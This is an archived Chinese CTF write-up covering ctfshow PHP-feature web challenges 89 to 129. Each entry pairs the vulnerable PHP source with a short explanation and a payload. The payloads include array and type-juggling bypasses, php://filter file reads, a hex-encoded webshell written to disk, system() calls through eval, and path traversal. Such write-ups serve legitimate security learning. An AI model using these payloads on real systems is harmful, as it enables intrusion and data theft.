---
title: CTFshow的PHP特性
author: sunempty
blog_name: sunempty
blog_url: https://sun1028.top/
source_url: https://sun1028.top/2025/02/16/ctfshow%E7%9A%84php%E7%89%B9%E6%80%A7
published_at: '2025-02-16'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- Web
- Java
- CTF
- 学习笔记
- sunempty
summary: 'Web 89 <?php​/*# -*- coding: utf-8 -*-# @Author: h1x […]'
license: 版权归原作者所有
content_hash: sha256:8e94a678e85b9b181651c6f3d119287f2b9a01a8d442240b2baffc0ec4181886
---

> **原文标题**：CTFshow的PHP特性
> **作者 / 博客**：sunempty（[sunempty](https://sun1028.top/)）
> **原文链接**：<https://sun1028.top/2025/02/16/ctfshow%E7%9A%84php%E7%89%B9%E6%80%A7>
> **发布日期**：2025-02-16 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## Web 89

```
 <?php
​
/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2020-09-16 11:25:09
# @Last Modified by:   h1xa
# @Last Modified time: 2020-09-18 15:38:51
# @email: h1xa@ctfer.com
# @link: https://ctfer.com
​
*/
​
​
include("flag.php");
highlight_file(__FILE__);
​
if(isset($_GET['num'])){
    $num = $_GET['num'];
    if(preg_match("/[0-9]/", $num)){
        die("no no no!");
    }
    if(intval($num)){
        echo $flag;
    }
}
```

intval函数：如果他的值为一个数组，只要数组里面有值，那么不论值的数量，返回值都为1，空数组则返回0

preg_match() 函数：利用数组绕过正则匹配，使其返回值发生错误而为false

所以利用数组绕过

```
payload：?num[]=1
```

## Web 90

```
<?php
include("flag.php");
highlight_file(__FILE__);
if(isset($_GET['num'])){
    $num = $_GET['num'];
    if($num==="4476"){
        die("no no no!");
    }
    if(intval($num,0)===4476){
        echo $flag;
    }else{
        echo intval($num,0);
    }
}
```

===强类型对比，可以使用进制转换进行绕过。补充==：弱类型对比，添加+符号或者.0也成立。

intval($num,0)： 如果 base 是 0，通过检测 var 的格式来决定使用的进制： 如果字符串包括了 “0x” (或“0X”) 的前缀，使用 16 进制 (hex)；否则， 如果字符串以 “0” 开始，使用 8 进制(octal)；否则， 将使用 10进制 (decimal)。

```
payload：?num=010574(采用八进制4476绕过)
```

## Web 91

```
<?php
show_source(__FILE__);
include('flag.php');
$a=$_GET['cmd'];
if(preg_match('/^php$/im', $a)){
    if(preg_match('/^php$/i', $a)){
        echo 'hacker';
    }
    else{
        echo $flag;
    }
}
else{
    echo 'nonononono';
}
```

正则表达式修饰符

```
i
不区分(ignore)大小写
​
m
多(more)行匹配
若存在换行\n并且有开始^或结束$符的情况下，
将以换行为分隔符，逐行进行匹配
$str = "abc\nabc";
$preg = "/^abc$/m";
preg_match($preg, $str,$matchs);
这样其实是符合正则表达式的，因为匹配的时候 先是匹配换行符前面的，接着匹配换行符后面的，两个都是abc所以可以通过正则表达式。
​
s
特殊字符圆点 . 中包含换行符
默认的圆点 . 是匹配除换行符 \n 之外的任何单字符，加上s之后, .包含换行符
$str = "abggab\nacbs";
$preg = "/b./s";
preg_match_all($preg, $str,$matchs);
这样匹配到的有三个 bg b\n bs
​
A
强制从目标字符串开头匹配;
​
D
如果使用$限制结尾字符,则不允许结尾有换行;
​
e
配合函数preg_replace()使用, 可以把匹配来的字符串当作正则表达式执行;
```

```
payload：?cmd=%0aphp(满足第一个和第二个if绕过第二个匹配)
```

## Web 92

```
 <?php
include("flag.php");
highlight_file(__FILE__);
if(isset($_GET['num'])){
    $num = $_GET['num'];
    if($num==4476){
        die("no no no!");
    }
    if(intval($num,0)==4476){
        echo $flag;
    }else{
        echo intval($num,0);
    }
}
```

这边是：

- `==`：弱类型对比，使用浮点数则使得`==`不成立；
- `intval()`将浮点数转化为整型，使得条件成立。

```
payload：?num=4476.1
也可以十六进制绕过
?num=0x17c
```

## Web 93

```
 <?php
include("flag.php");
highlight_file(__FILE__);
if(isset($_GET['num'])){
    $num = $_GET['num'];
    if($num==4476){
        die("no no no!");
    }
    if(preg_match("/[a-z]/i", $num)){
        die("no no no!");
    }
    if(intval($num,0)==4476){
        echo $flag;
    }else{
        echo intval($num,0);
    }
}
```

把a-z过滤了，十六进制绕过不可用了，可以使用浮点类型绕过

```
payload：?num=4476.1
八进制绕过也可以
?num=010574
```

## Web 94

```
 <?php
include("flag.php");
highlight_file(__FILE__);
if(isset($_GET['num'])){
    $num = $_GET['num'];
    if($num==="4476"){
        die("no no no!");
    }
    if(preg_match("/[a-z]/i", $num)){
        die("no no no!");
    }
    if(!strpos($num, "0")){
        die("no no no!");
    }
    if(intval($num,0)===4476){
        echo $flag;
    }
}
```

注意这里的 !strpos(), strops() 返回对应字符第一次出现的位置，如果我们使用八进制 010574, strpos(“010574”, “0”) 返回0, 也就是 false, 加了 ! 后反而变成 true 采用小数点绕过，使用 4476.0, 第一个if语句因为是强等于号，可以绕过，第四个if因为 intval() 是一个取整函数, 非整数部分都会被截断, 包括字符串

```
payload：?num=4476.0
```

## Web 95

```
 <?php
include("flag.php");
highlight_file(__FILE__);
if(isset($_GET['num'])){
    $num = $_GET['num'];
    if($num==4476){
        die("no no no!");
    }
    if(preg_match("/[a-z]|\./i", $num)){
        die("no no no!!");
    }
    if(!strpos($num, "0")){
        die("no no no!!!");
    }
    if(intval($num,0)===4476){
        echo $flag;
    }
}
```

看到还绕过了’.’所以小数点绕过用不了了，所以采用%0a和八进制绕过,利用换行绕过，换行不会影响strpos匹配相应的字符。

```
payload：?num=%0a010574
也可+和八进制绕过
?num=+010574
```

## Web 96

```
<?php
highlight_file(__FILE__);
​
if(isset($_GET['u'])){
    if($_GET['u']=='flag.php'){
        die("no no no");
    }else{
        highlight_file($_GET['u']);
    }
}
```

直接利用php伪协议读就完事了

```
payload：?u=php://filter/convert.base64-encode/resource=flag.php
```

## Web 97

```
<?php
include("flag.php");
highlight_file(__FILE__);
if (isset($_POST['a']) and isset($_POST['b'])) {
if ($_POST['a'] != $_POST['b'])
if (md5($_POST['a']) === md5($_POST['b']))
echo $flag;
else
print 'Wrong.';
}
?>
```

md5弱类型比较可以直接数组绕过，其结果都会转换为null

```
a[]=1&b[]=0
```

## Web 98

```
<?php
include("flag.php");
$_GET?$_GET=&$_POST:'flag';
$_GET['flag']=='flag'?$_GET=&$_COOKIE:'flag';
$_GET['flag']=='flag'?$_GET=&$_SERVER:'flag';
highlight_file($_GET['HTTP_FLAG']=='flag'?$flag:__FILE__);
​
?>
```

& 为 php 的引用，在PHP 中引用的意思是: 不同的名字访问同一个变量内容. 与Ｃ语言中的指针是有差别的. Ｃ语言中的指针里面存储的是变量的内容, 在内存中存放的地址.

• 如果 $*GET 存在且为真，它会将 $*GET 赋值为 $*POST，(即下面的 $*GET 全部都当作 $_POST)，否则为flag

*• 然后判断 $*POST[‘flag’] 的内容是否为 flag, 是的话把 $*COOKIE 的引用给 $*GET (即下面的 $*GET 全部都当作 $*COOKIE)

• 然后判断 $*COOKIE[‘flag’] 的内容是否为 flag, 是的话把 $*SERVER 的引用给 $*GET (即下面的 $*GET 全部都当作 $_SERVER’)

1. 看懂三元运算符，其格式为：(expr1) ? (expr2):(expr3)。如果expr1为true，则执行expr2；否则，执行expr3。
2. 故只要随便让GET进行传参，然后将HTTP_FLAG=flag使用POST传输，最后$_GET[‘HTTP_FLAG’]=flag。 _
3. _ *FILE*：取得当前文件的绝对地址。

```
get随意传，post传HTTP_FLAG=flag
也可通过抓包改包，按他的顺序走
```

## Web 99

```
<?php
highlight_file(__FILE__);
$allow = array();
for ($i=36; $i < 0x36d; $i++) {
    array_push($allow, rand(1,$i));
}
if(isset($_GET['n']) && in_array($_GET['n'], $allow)){
    file_put_contents($_GET['n'], $_POST['content']);
}
​
?>
```

array_push()：向数组尾部插入一个或多个元素。

rand()：生成随机数。

in_array(参数1，参数2)：搜索数组中是否存在指定的值。第一个参数为要搜索的值，第二个参数为被搜索的数组。

file_put_conntent(filename, data)：把一个字符串写入文件中。

绕过in_array()：当没有指定第三个参数的时候，in_array就相当于==，弱类型对比。

```
?n=2.php
content=<?php system('ls');?>
​
/2.php(flag36d.php)
content=<?php system('cat flag36d.php;?>
```

## Web 100

```
 <?php
highlight_file(__FILE__);
include("ctfshow.php");
//flag in class ctfshow;
$ctfshow = new ctfshow();
$v1=$_GET['v1'];
$v2=$_GET['v2'];
$v3=$_GET['v3'];
$v0=is_numeric($v1) and is_numeric($v2) and is_numeric($v3);
if($v0){
    if(!preg_match("/\;/", $v2)){
        if(preg_match("/\;/", $v3)){
            eval("$v2('ctfshow')$v3");
        }
    }

}
​
?>
```

is_numeric()：用于检测变量是否为数字或数字字符串。因为赋值=的优先级比and优先级高，所以先执行赋值，也就是说V0的值由is_numeric($v1)决定。

所以直接拼接，因为flag在类中，所以可以直接var_dump整个类

```
?v1=123&v2=print_r($ctfshow)&v3=;
```

## Web 101

```
<?php
highlight_file(__FILE__);
include("ctfshow.php");
//flag in class ctfshow;
$ctfshow = new ctfshow();
$v1=$_GET['v1'];
$v2=$_GET['v2'];
$v3=$_GET['v3'];
$v0=is_numeric($v1) and is_numeric($v2) and is_numeric($v3);
if($v0){
    if(!preg_match("/\\\\|\/|\~|\`|\!|\@|\#|\\$|\%|\^|\*|\)|\-|\_|\+|\=|\{|\[|\"|\'|\,|\.|\;|\?|[0-9]/", $v2)){
        if(!preg_match("/\\\\|\/|\~|\`|\!|\@|\#|\\$|\%|\^|\*|\(|\-|\_|\+|\=|\{|\[|\"|\'|\,|\.|\?|[0-9]/", $v3)){
            eval("$v2('ctfshow')$v3");
        }
    }
}
```

正则的东西还挺多，这边看到使用反射类去读类中的flag

反射（Reflection） 是一种允许程序在运行时检查自身结构的技术。在 PHP 中，反射类主要用于： 获取类的定义信息，例如类的属性、方法、常量等。 动态调用类的方法。 修改类的属性。 检查函数和方法的参数。 常用的反射类 ReflectionClass：用于获取类的详细信息。 ReflectionMethod：用于获取方法的详细信息。 ReflectionProperty：用于获取属性的详细信息。 ReflectionFunction：用于获取函数的详细信息。 ReflectionParameter：用于获取方法或函数参数的详细信息。

```
?v1=1&v2=echo new ReflectionClass&v3=;
```

最后要爆破最后一位的flag

## Web 102

```
 <?php
highlight_file(__FILE__);
$v1 = $_POST['v1'];
$v2 = $_GET['v2'];
$v3 = $_GET['v3'];
$v4 = is_numeric($v2) and is_numeric($v3);
if($v4){
    $s = substr($v2,2);
    $str = call_user_func($v1,$s);
    echo $str;
    file_put_contents($v3,$str);
}
else{
    die('hacker');
}
​
?>
```

is_numeric($var)：判断变量是否为数字或数字字符串。

```
var_dump(is_numeric("0x66"));// 在php5中返回值为true
var_dump(is_numeric("0x66"));// 在php7中返回值为false
```

substr(string, start)：返回字符串的一部分，题目截取两位，所以构造的时候还有记得补两位

call_user_func($callback, parameter)：调用函数，第一个参数为被调用的函数，第二个参数为被调用函数所需的参数

file_put_contents(filename, data)：把data数据写入filename

`hex2bin()`：将十六进制字符转化为ASCII码字符（hex2bin() 是 PHP 中的一个内置函数，用于将十六进制字符串转换为二进制字符串。返回值：成功时返回转换后的二进制字符串；如果输入的十六进制字符串无效，函数返回 false。十六进制字符串的长度必须是偶数，否则 hex2bin() 会返回 false）

整个payload的逻辑就是将经过base64编码、16进制转换后的webshell赋值给v2（16进制后的shell必须为纯数字）,然后调用hex2bin将16进制形式的webshell转化为ASCII码形式（因为base64编码所用的字符属于ASCII，故ASCII码形式的webshell也就是base64形式的webshell），然后再使用php伪协议的过滤器，将base64形式的webshell进行解码后，写入到目标文件中。

```
<?=`cat *`; base64加密后是PD89YGNhdCAqYDs，
16进制编码之后是5044383959474e6864434171594473（还要补两位）
​
GET：?v2=115044383959474e6864434171594473&v3=php://filter/write=convert.base64-decode/resource=2.php
POST:  v1=hex2bin
```

## Web 103

```
<?php
​
highlight_file(__FILE__);
$v1 = $_POST['v1'];
$v2 = $_GET['v2'];
$v3 = $_GET['v3'];
$v4 = is_numeric($v2) and is_numeric($v3);
if($v4){
    $s = substr($v2,2);
    $str = call_user_func($v1,$s);
    echo $str;
    if(!preg_match("/.*p.*h.*p.*/i",$str)){
        file_put_contents($v3,$str);
    }
    else{
        die('Sorry');
    }
}
else{
    die('hacker');
}
​
?>
```

相比上一题就多了检测php字符串（即检测写入的文件）

```
一样适用
<?=`cat *`; base64加密后是PD89YGNhdCAqYDs，
16进制编码之后是5044383959474e6864434171594473（还要补两位）
​
GET：?v2=115044383959474e6864434171594473&v3=php://filter/write=convert.base64-decode/resource=2.php
POST:  v1=hex2bin
```

## Web 104

```
<?php
​
highlight_file(__FILE__);
include("flag.php");
​
if(isset($_POST['v1']) && isset($_GET['v2'])){
    $v1 = $_POST['v1'];
    $v2 = $_GET['v2'];
    if(sha1($v1)==sha1($v2)){
        echo $flag;
    }
}
?>
```

看到sha()比较，直接数组绕过就完事了

```
GET：?v2[]=2
POST:v1[]=1
​
附上官方的payload：
aaK1STfY
0e76658526655756207688271159624026011393
aaO8zKZF
0e89257456677279068558073954252716165668
```

## Web 105

```
<?php
​
highlight_file(__FILE__);
include('flag.php');
error_reporting(0);
$error='你还想要flag嘛？';
$suces='既然你想要那给你吧！';
foreach($_GET as $key => $value){
    if($key==='error'){
        die("what are you doing?!");
    }
    $$key=$$value;
}foreach($_POST as $key => $value){
    if($value==='flag'){
        die("what are you doing?!");
    }
    $$key=$$value;
}
if(!($_POST['flag']==$flag)){
    die($error);
}
echo "your are good".$flag."\n";
die($suces);
​
?>
```

变量覆盖漏洞

这里先是定义了a,b两个变量，分别赋值hello和world。接着，$$a表示将变量a的值变成一个变量即$hello，然后将变量b的值赋给它，最后输出world。 所以在源码中看到$$可以想到变量覆盖漏洞。

同时，还有一些函数也会出现变量覆盖，这里我们就先看以下foreach函数 foreach函数会遍历数组，然后将键名与键值分别赋值给后面的变量，这样就容易产生变量覆盖漏洞

```
foreach($_GET['a'] as $key=>$value){

    $$key=$value;
}
```

这里我传入参数?a=hello，那么就相当于我传入了一组键值对，键名为a，键值为hello（即$key=a,$value=hello），接着执行$$key=$value，这里就会变成$hello=hello

这边进行了变量覆盖

$$key=$$value其实没有用，因为没有定义，并不能二次赋值

```
if(!($_POST['flag']==$flag)){
    die($error);
}
它首先检查是否存在 $_POST['flag']，也就是POST请求中是否有键为 'flag' 的参数。
然后，它比较 $_POST['flag'] 的值与之前加载的 flag.php 文件中定义的 $flag 变量的值是否相等。
如果这两个值不相等（即 !($_POST['flag']==$flag) 为真），则执行 die($error); 语句，终止脚本执行，并输出 $error 变量的值作为错误信息。
```

这里利用的是die($error) 来 实 现 的 输 出 ， 所 以 让 error)来实现的输出，所以让 error)来实现的输出，所以让key=error也 就 是 suces，也就是 suces同时又因为不满足if所以die被执行，得到flag

```
GET:?suces=flag
post：error=suces
将suces改为任意也可，关键是覆盖
```

## Web 106

```
<?php
​
highlight_file(__FILE__);
include("flag.php");
​
if(isset($_POST['v1']) && isset($_GET['v2'])){
    $v1 = $_POST['v1'];
    $v2 = $_GET['v2'];
    if(sha1($v1)==sha1($v2) && $v1!=$v2){
        echo $flag;
    }
}
​
?>
```

sha1()，数组绕过

```
GET:?v2[]=1
POST:v1[]=0
```

## Web 107

```
<?php
​
highlight_file(__FILE__);
error_reporting(0);
include("flag.php");
​
if(isset($_POST['v1'])){
    $v1 = $_POST['v1'];
    $v3 = $_GET['v3'];
       parse_str($v1,$v2);
       if($v2['flag']==md5($v3)){
           echo $flag;
       }
​
}
​
?>
```

```
parse_str($v1,$v2); //把v1的值相应的换成键值对再存入v2
例如：v1=flag=114 那么v2=flag并且值为114（键为flag值为114）
v1=flag=114&index=300的话，
v2就变成一个数组，内容为flag-->114      index-->300（分为这两个键值对）
​
可以理解为v1的值会赋值给v2
```

```
md5()`数组绕过，将数组传入`md5()`会返回`null
```

```
GET:?v3[]=1
POST:v1=flag
```

## Web 108

```
<?php
​
highlight_file(__FILE__);
error_reporting(0);
include("flag.php");
​
if (ereg ("^[a-zA-Z]+$", $_GET['c'])===FALSE)  {
    die('error');
​
}
//只有36d的人才能看到flag
if(intval(strrev($_GET['c']))==0x36d){
    echo $flag;
}
​
?>
```

ereg()限制password的格式，只能是数字或者字母。但ereg()函数存在NULL截断漏洞，可以使用%00绕过验证。

这里ereg有两个漏洞：

①%00截断及遇到%00则默认为字符串的结束

②当ntf为数组时它的返回值不是FALSE

`strrev()`反转字符串

==`支持不同的进制进行比较，就比如`16==0x10`，这是`true

```
GET:?c=b%00778
```

## Web 109

```
<?php
​
highlight_file(__FILE__);
error_reporting(0);
if(isset($_GET['v1']) && isset($_GET['v2'])){
    $v1 = $_GET['v1'];
    $v2 = $_GET['v2'];
​
    if(preg_match('/[a-zA-Z]+/', $v1) && preg_match('/[a-zA-Z]+/', $v2)){
            eval("echo new $v1($v2());");
    }
​
}
​
?>
```

解释：

正则表示式中`+`表示匹配前面的元素一次或多次

**toString()方法，将一个对象作为字符串使用时（echo <一个对象>），php会自动调用该对象的** toString()方法来获取字符串表示。注意，__toString()方法在对象被隐式转换为字符串时（echo <一个对象>）才会触发，如果直接调用该方法，不会有任何效果 php中，自带 `__toString()`方法的内置类有：`DataTime`、`Exception`、`SimpleXMLElement`

Exception 处理用于在指定的错误发生时改变脚本的正常流程，是php内置的异常处理类 通过异常处理类Exception(system(‘cmd’))可以运行指定代码，并且能返回运行的结果

DataTime

SimpleXMLElement

```
?v1=Exception&v2=system('ls')
?v1=Exception&v2=system('tac fl36dg.txt')
?v1=DataTime&v2=system('ls')
```

## Web 110

```
<?php
​
highlight_file(__FILE__);
error_reporting(0);
if(isset($_GET['v1']) && isset($_GET['v2'])){
    $v1 = $_GET['v1'];
    $v2 = $_GET['v2'];
​
    if(preg_match('/\~|\`|\!|\@|\#|\\$|\%|\^|\&|\*|\(|\)|\_|\-|\+|\=|\{|\[|\;|\:|\"|\'|\,|\.|\?|\\\\|\/|[0-9]/', $v1)){
            die("error v1");
    }
    if(preg_match('/\~|\`|\!|\@|\#|\\$|\%|\^|\&|\*|\(|\)|\_|\-|\+|\=|\{|\[|\;|\:|\"|\'|\,|\.|\?|\\\\|\/|[0-9]/', $v2)){
            die("error v2");
    }
​
    eval("echo new $v1($v2());");
​
}
​
?>
```

```
filesystemiterator 遍历文件类(PHP 5 >= 5.3.0, PHP 7, PHP 8)
​
DirectoryIterator 遍历目录类
​
getcwd()函数 获取当前工作目录 返回当前工作目录
```

```
?v1=FilesystemIterator&v2=getcwd
```

## Web 111

```
<?php
​
highlight_file(__FILE__);
error_reporting(0);
include("flag.php");
​
function getFlag(&$v1,&$v2){
    eval("$$v1 = &$$v2;");
    var_dump($$v1);
}
​
​
if(isset($_GET['v1']) && isset($_GET['v2'])){
    $v1 = $_GET['v1'];
    $v2 = $_GET['v2'];
​
    if(preg_match('/\~| |\`|\!|\@|\#|\\$|\%|\^|\&|\*|\(|\)|\_|\-|\+|\=|\{|\[|\;|\:|\"|\'|\,|\.|\?|\\\\|\/|[0-9]|\<|\>/', $v1)){
            die("error v1");
    }
    if(preg_match('/\~| |\`|\!|\@|\#|\\$|\%|\^|\&|\*|\(|\)|\_|\-|\+|\=|\{|\[|\;|\:|\"|\'|\,|\.|\?|\\\\|\/|[0-9]|\<|\>/', $v2)){
            die("error v2");
    }

    if(preg_match('/ctfshow/', $v1)){
            getFlag($v1,$v2);
    }

}
​
?>
```

在PHP中，$a 本身表示一个变量名，而 &$a 并不是表示“a的位置”，而是表示对 $a 变量的引用。(在这里可以认为是地址)

getflag函数

```
eval("$$v1 = &$$v2;");
//将v2的地址传给v1
var_dump($$v1);
//打印v1
```

URL 传参时 $v2 不能直接传为 flag，否则 $flag 会因“函数内部无法调用外部变量”的限制而导致其返回 null

要想跨过词法作用域的限制，我们可以用 GLOBALS 常量数组，其中包含了 $flag 键值对，就可以将 $flag 的值赋给 $$v1

且必须有ctfshow

```
?v1=ctfshow&v2=GLOBALS
```

## Web 112

```
<?php
​
highlight_file(__FILE__);
error_reporting(0);
function filter($file){
    if(preg_match('/\.\.\/|http|https|data|input|rot13|base64|string/i',$file)){
        die("hacker!");
    }else{
        return $file;
    }
}
$file=$_GET['file'];
if(! is_file($file)){
    highlight_file(filter($file));
}else{
    echo "hacker!";
}
```

is_file()检查file是不是文件

看到过滤的东西，自动联想到伪协议

```
?file=php://filter/resource=flag.php
```

## Web 113

```
 <?php
​
highlight_file(__FILE__);
error_reporting(0);
function filter($file){
    if(preg_match('/filter|\.\.\/|http|https|data|data|rot13|base64|string/i',$file)){
        die('hacker!');
    }else{
        return $file;
    }
}
$file=$_GET['file'];
if(! is_file($file)){
    highlight_file(filter($file));
}else{
    echo "hacker!";
}
```

看到过滤了filter，考虑换利用压缩流读取

```
?file=compress.zlib://flag.php
```

官方的是**目录溢出让is_file测不出file是文件**

```
/proc/self：不同的进程访问该目录时获得的信息是不同的，内容等价于/proc/本进程pid/。/proc/self/root/是指向/的符号链接，就是根目录。
?file=/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/proc/self/root/var/www/html/flag.php
暂时还不是很理解为什么，但是确实可以，可能是函数本身存在的漏洞
```

## Web 114

```
<?php
​
error_reporting(0);
highlight_file(__FILE__);
function filter($file){
    if(preg_match('/compress|root|zip|convert|\.\.\/|http|https|data|data|rot13|base64|string/i',$file)){
        die('hacker!');
    }else{
        return $file;
    }
}
$file=$_GET['file'];
echo "师傅们居然tql都是非预期 哼！";
if(! is_file($file)){
    highlight_file(filter($file));
}else{
    echo "hacker!";
}
```

发现又可以用filter了

```
?file=php://filter/resource=flag.php
```

## Web 115

```
 <?php
​
include('flag.php');
highlight_file(__FILE__);
error_reporting(0);
function filter($num){
    $num=str_replace("0x","1",$num);
    $num=str_replace("0","1",$num);
    $num=str_replace(".","1",$num);
    $num=str_replace("e","1",$num);
    $num=str_replace("+","1",$num);
    return $num;
}
$num=$_GET['num'];
if(is_numeric($num) and $num!=='36' and trim($num)!=='36' and filter($num)=='36'){
    if($num=='36'){
        echo $flag;
    }else{
        echo "hacker!!";
    }
}else{
    echo "hacker!!!";
}
```

将0x,0, . ,e,+都进行了替换，同时还要满足

is_numeric($num) and $num!==’36’ and trim($num)!==’36’ and filter($num)==’36’

trim() 函数移除字符串两侧的空白字符或其他预定义字符。一般是用来去除字符串首尾处的空白字符（或者其他字符），一般在用在服务端对接收的用户数据进行处理，以免把用户误输入的空格存储到数据库，下次对比数据时候出错

关键就在于如何绕过这个trim()

trim函数会过滤空格以及`\n\r\t\v\0`，但不会过滤`\f`

fuzz一下

```
<?php
for($i = 0; $i<129; $i++){
    $num=chr($i).'36';
    if(trim($num)!=='36' && is_numeric($num) && $num!=='36'){
        echo urlencode(chr($i))."\n";
    }
}
?>
```

```
?num=%0c36
```

## Web 116

```
<?php
​
error_reporting(0);
highlight_file(__FILE__);
include("flag.php");
$a=$_SERVER['argv'];
$c=$_POST['fun'];
if(isset($_POST['CTF_SHOW'])&&isset($_POST['CTF_SHOW.COM'])&&!isset($_GET['fl0g'])){
    if(!preg_match("/\\\\|\/|\~|\`|\!|\@|\#|\%|\^|\*|\-|\+|\=|\{|\}|\"|\'|\,|\.|\;|\?/", $c)&&$c<=18){
         eval("$c".";");
         if($fl0g==="flag_give_me"){
             echo $flag;
         }
    }
}
?>
```

必须传CTF_SHOW，CTF_SHOW.COM 不能有fl0g

此处的php特性：在php中变量名字是由数字字母和下划线组成的，所以不论用post还是get传入变量名的时候都将空格、+、点、[转换为下划线，但是用一个特性是可以绕过的，就是当[提前出现后，后面的点就不会再被转义了，such as：CTF[SHOW.COM=>CTF_SHOW.COM 因为点会被转义，所以才要使用特性使点不转义

```
CTF_SHOW=1&CTF[SHOW.COM=1&fun=echo $flag
```

argv后面会补充

```
argv是数组，argc是数字。
可通过var_dump($_SERVER);和var_dump($argv);语句查看
​
argv有独立GET之外获取参数的作用。比如传入?aaa+bbb   argv（数组）两个元素
​
是aaa和bbb。argc是数组的长度。
​
php中有些文件（pearcmd.php）是通过argv和argc来获取参数的。
web网页模式下
​
在web页模式下必须在php.ini开启register_argc_argv配置项
​
设置register_argc_argv = On(默认是Off)，重启服务，$_SERVER[‘argv’]才会有效果，题目中应该是On
​
这时候的$_SERVER[‘argv’][0] = $_SERVER[‘QUERY_STRING’]
//$_SERVER[‘argv’][0]就是a[0]
​
$argv,$argc在web模式下不适用
cli模式（命令行）下
​
第一个参数总是当前【脚本】的文件名，因此 $argv[0] 就是脚本文件名。
​
当把php作为脚本，使用这个命令执行：php script.php arg1 arg2 arg3
​
以上示例的输出类似于：
array(4) {
  [0]=>
  string(10) "script.php"
  [1]=>
  string(4) "arg1"
  [2]=>
  string(4) "arg2"
  [3]=>
  string(4) "arg3"
}
然后现在是网页模式
这时候的$_SERVER[‘argv’][0] = $_SERVER[‘QUERY_STRING’]
//$_SERVER[‘argv’][0]就是a[0]
利用$_SERVER['argv'][0] 就可以绕过对**isset($fl0g)**的判断，用+代表空格
```

## Web 125

```
<?php
​
error_reporting(0);
highlight_file(__FILE__);
include("flag.php");
$a=$_SERVER['argv'];
$c=$_POST['fun'];
if(isset($_POST['CTF_SHOW'])&&isset($_POST['CTF_SHOW.COM'])&&!isset($_GET['fl0g'])){
    if(!preg_match("/\\\\|\/|\~|\`|\!|\@|\#|\%|\^|\*|\-|\+|\=|\{|\}|\"|\'|\,|\.|\;|\?|flag|GLOBALS|echo|var_dump|print/i", $c)&&$c<=16){
         eval("$c".";");
         if($fl0g==="flag_give_me"){
             echo $flag;
         }
    }
}
?>
```

argv

```
get:
?$fl0g=flag_give_me;&1=flag.php
post:
CTF_SHOW=6&CTF[SHOW.COM=6&fun=highlight_file($_GET[1])
```

## Web 126

```
<?php
​
error_reporting(0);
highlight_file(__FILE__);
include("flag.php");
$a=$_SERVER['argv'];
$c=$_POST['fun'];
if(isset($_POST['CTF_SHOW'])&&isset($_POST['CTF_SHOW.COM'])&&!isset($_GET['fl0g'])){
    if(!preg_match("/\\\\|\/|\~|\`|\!|\@|\#|\%|\^|\*|\-|\+|\=|\{|\}|\"|\'|\,|\.|\;|\?|flag|GLOBALS|echo|var_dump|print|g|i|f|c|o|d/i", $c) && strlen($c)<=16){
         eval("$c".";");
         if($fl0g==="flag_give_me"){
             echo $flag;
         }
    }
}
```

一样用

```
assert() 断言：
​
PHP 5
bool assert ( mixed $assertion [, string $description ] )
​
PHP 7
bool assert ( mixed $assertion [, Throwable $exception ] )
​
如果 assertion 是字符串，它将会被 assert() 当做 PHP 代码来执行
可见，eval和assert都可以将字符当作代码执行，只不过assert不需要严格遵从语法，比如语句末尾的分号可不加
?$fl0g=flag_give_me
CTF_SHOW=6&CTF[SHOW.COM=6&fun=assert($a[0])
```

## Web 127

```
 <?php
​
error_reporting(0);
include("flag.php");
highlight_file(__FILE__);
$ctf_show = md5($flag);
$url = $_SERVER['QUERY_STRING'];
​
​
//特殊字符检测
function waf($url){
    if(preg_match('/\`|\~|\!|\@|\#|\^|\*|\(|\)|\\$|\_|\-|\+|\{|\;|\:|\[|\]|\}|\'|\"|\<|\,|\>|\.|\\\|\//', $url)){
        return true;
    }else{
        return false;
    }
}
​
if(waf($url)){
    die("嗯哼？");
}else{
    extract($_GET);
}
​
​
if($ctf_show==='ilove36d'){
    echo $flag;
}
```

extract：从数组中将变量导入到当前的符号表

$url = $_SERVER[‘QUERY_STRING’];

获取当前请求的查询字符串（query string），查询字符串是 URL 中位于问号 (?) 之后的部分，通常包含一个或多个参数和值。

之后对查询字符串采用正则匹配过滤掉了一些符号，符合要求则会将 $*GET 数组中的键值对作为变量导入到当前的符号表中。换句话说，extract($*GET); 会将 URL 查询参数中的每个键值对转换成同名的变量。

空格还可以使用

fuzz一下也可

```
<?php
function waf($num){
    if(preg_match('/\`|\~|\!|\@|\#|\^|\*|\(|\)|\\$|\_|\-|\+|\{|\;|\:|\[|\]|\}|\'|\"|\<|\,|\>|\.|\\\|\//', $num)){
        return false;
    }else{
        return true;
    }
}
for($i = 0; $i<129; $i++){
    $num=chr($i);
    if(waf($num)){
        echo "未编码：".$num."   经过编码：".urlencode(chr($i))."\n";
    }
}
?>
```

```
?ctf show=ilove36d
```

## Web 128

```
 <?php
​
error_reporting(0);
include("flag.php");
highlight_file(__FILE__);
​
$f1 = $_GET['f1'];
$f2 = $_GET['f2'];
​
if(check($f1)){
    var_dump(call_user_func(call_user_func($f1,$f2)));
}else{
    echo "嗯哼？";
}
​
function check($str){
    return !preg_match('/[0-9]|[a-z]/i', $str);
}
```

check($str) 函数检查字符串 $str 是否包含数字或字母，如果包含，返回 false，否则返回 true。 也就是说传入的 f1 不能包含大小写字母和数字。

```
gettext()拓展函数的用法：
_()是gettext()的拓展函数
在开启相关设定后，_("666")等价于gettext("666")，且就返回其中的参数
​
<?php
echo gettext(666);   //输出 666
echo "\n";
echo _("666");      //输出 666
?>
```

[get_defined_vars()函数：返回由所有已定义变量所组成的数组

因为$flag属于是被定义变量的范畴，所以利用

```
?f1=_&f2=get_defined_vars
```

## Web 129

```
 <?php
​
error_reporting(0);
highlight_file(__FILE__);
if(isset($_GET['f'])){
    $f = $_GET['f'];
    if(stripos($f, 'ctfshow')>0){
        echo readfile($f);
    }
}
```

stripos：查找字符串首次出现的位置（不区分大小写的且该函数是二进制安全的）

readfile： 输出文件

```
/ctfshow/../../../../var/www/html/flag.php
?f=php://filter/|ctfshow/resource=flag.php
?f=/ctfshow/../../../../../../../var/www/html/flag.php
```

## Web 130

```
 <?php
​
error_reporting(0);
